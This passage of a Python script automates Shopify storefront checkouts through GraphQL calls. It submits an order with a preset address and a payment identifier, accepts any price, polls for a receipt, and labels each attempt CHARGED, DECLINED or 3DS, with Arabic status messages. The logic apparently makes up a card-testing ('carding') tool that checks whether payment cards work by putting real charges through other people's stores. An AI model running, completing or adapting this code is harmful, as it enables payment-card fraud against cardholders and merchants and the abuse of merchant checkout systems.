                    codes = [e.get('code') for e in completion['errors'] if 'code' in e]
                    soft = {'TAX_NEW_TAX_MUST_BE_ACCEPTED', 'WAITING_PENDING_TERMS'}
                    non_soft = [c for c in codes if c not in soft]
                    if non_soft:
                        translated = [translate_error(c) for c in non_soft]
                        result["status"] = self._map_error(non_soft)
                        result["message"] = " · ".join(translated)
                        return result
                    if attempt == 0 and all(c in soft for c in codes):
                        await asyncio.sleep(2)
                        continue

                if completion.get('reason'):
                    result["status"] = "DECLINED"
                    result["message"] = translate_error(completion['reason'])
                    return result

                if receipt_id:
                    poll_payload = self._build_poll_payload(receipt_id, session_token)
                    for _ in range(10):
                        await asyncio.sleep(3)
                        try:
                            pr = await session.post(graphql_url,
                                                    headers=graphql_headers,
                                                    json=poll_payload)
                            if pr.status_code != 200:
                                continue
                            receipt = pr.json().get('data', {}).get('receipt', {})
                            tn = receipt.get('__typename', '')

                            if tn == 'ProcessedReceipt' or 'orderIdentity' in receipt:
                                result["status"] = "CHARGED"
                                result["order"] = (receipt.get('orderIdentity') or {}).get('id', 'N/A')
                                result["message"] = "تم الدفع بنجاح"
                                return result

                            if tn == 'ActionRequiredReceipt':
                                result["status"] = "3DS"
                                result["message"] = "البطاقة تحتاج تحقق 3D Secure"
                                return result

                            if tn == 'FailedReceipt':
                                err = (receipt.get('processingError') or {}).get('code', 'DECLINED')
                                result["status"] = "DECLINED"
                                result["message"] = translate_error(err)
                                return result
                        except Exception:
                            continue

                    result["status"] = "UNKNOWN"
                    result["message"] = "انتهت المحاولات دون نتيجة واضحة"
                    return result

            except Exception as e:
                if attempt == 0:
                    await asyncio.sleep(2)
                    continue
                result["message"] = f"GraphQL: {type(e).__name__}"
                return result

        result["message"] = "لم يتم استلام receipt من Shopify"
        return result

    def _map_error(self, codes):
        for c in [c.upper() for c in codes]:
            if "DECLIN" in c or "INSUFFICIENT" in c or "CARD" in c or "FRAUD" in c:
                return "DECLINED"
            if "3DS" in c or "AUTHENTICATION" in c:
                return "3DS"
        return "ERROR"

    def _build_submit_payload(self, session_token, queue_token, stable_id,
                              payment_id, add1, city, state_short, zip_code,
                              fname, lname, phone, email, variant_id, token,
                              rpid, site_url, sessionid):
        addr = {'streetAddress': {
            'address1': add1, 'address2': '', 'city': city,
            'countryCode': 'US', 'postalCode': zip_code, 'company': '',
            'firstName': fname, 'lastName': lname,
            'zoneCode': state_short, 'phone': phone,
        }}
        return {
            'query': 'mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}',
            'variables': {
                'input': {
                    'checkpointData': None,
                    'sessionInput': {'sessionToken': session_token},
                    'queueToken': queue_token,
                    'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                    'delivery': {'deliveryLines': [{
                        'selectedDeliveryStrategy': {
                            'deliveryStrategyMatchingConditions': {
                                'estimatedTimeInTransit': {'any': True},
                                'shipments': {'any': True},
                            },
                            'options': {},
                        },
                        'targetMerchandiseLines': {'lines': [{'stableId': stable_id}]},
                        'destination': addr,
                        'deliveryMethodTypes': ['SHIPPING'],
                        'expectedTotalPrice': {'any': True},
                        'destinationChanged': True,
                    }], 'noDeliveryRequired': [], 'useProgressiveRates': False,
                        'prefetchShippingRatesStrategy': None},
                    'merchandise': {'merchandiseLines': [{
                        'stableId': stable_id,
                        'merchandise': {'productVariantReference': {
                            'id': f'gid://shopify/ProductVariantMerchandise/{variant_id}',
                            'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                            'properties': [], 'sellingPlanId': None,
                            'sellingPlanDigest': None}},
                        'quantity': {'items': {'value': 1}},
                        'expectedTotalPrice': {'any': True},
                        'lineComponentsSource': None, 'lineComponents': [],
                    }]},
                    'payment': {
                        'totalAmount': {'any': True},
                        'paymentLines': [{
                            'paymentMethod': {'directPaymentMethod': {
                                'paymentMethodIdentifier': payment_id,
                                'sessionId': sessionid,
                                'billingAddress': addr,
                                'cardSource': None}},
                            'amount': {'any': True}, 'dueAt': None,
                        }],
                        'billingAddress': addr,
                    },
                    'buyerIdentity': {
                        'buyerIdentity': {
                            'presentmentCurrency': 'USD', 'countryCode': 'US'},
                        'contactInfoV2': {'emailOrSms': {
                            'value': email, 'emailOrSmsChanged': False}},
                        'marketingConsent': [{'email': {'value': email}}],
                        'shopPayOptInPhone': {'countryCode': 'US'},
                    },
                    'tip': {'tipLines': []},
                    'taxes': {
                        'proposedAllocations': None,
                        'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': 'USD'}},
                        'proposedTotalIncludedAmount': None,
                        'proposedMixedStateTotalAmount': None,
                        'proposedExemptions': [],
                    },
                    'note': {'message': None, 'customAttributes': []},
                    'localizationExtension': {'fields': []},
                    'nonNegotiableTerms': None,
                    'scriptFingerprint': {
                        'signature': None, 'signatureUuid': None,
                        'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                        'shippingScriptChanges': []},
                    'optionalDuties': {'buyerRefusesDuties': False},
                },
                'attemptToken': f'{token}-{random.random()}',
                'metafields': [],
                'analytics': {
                    'requestUrl': f'{site_url}/checkouts/cn/{token}',
                    'pageId': rpid,
                },
            },
            'operationName': 'SubmitForCompletion',
        }

    def _build_poll_payload(self, receipt_id, session_token):
        return {
            'query': 'query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}',
            'variables': {'receiptId': receipt_id, 'sessionToken': session_token},
            'operationName': 'PollForReceipt',
        }


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nInterrupted by user, exiting.")
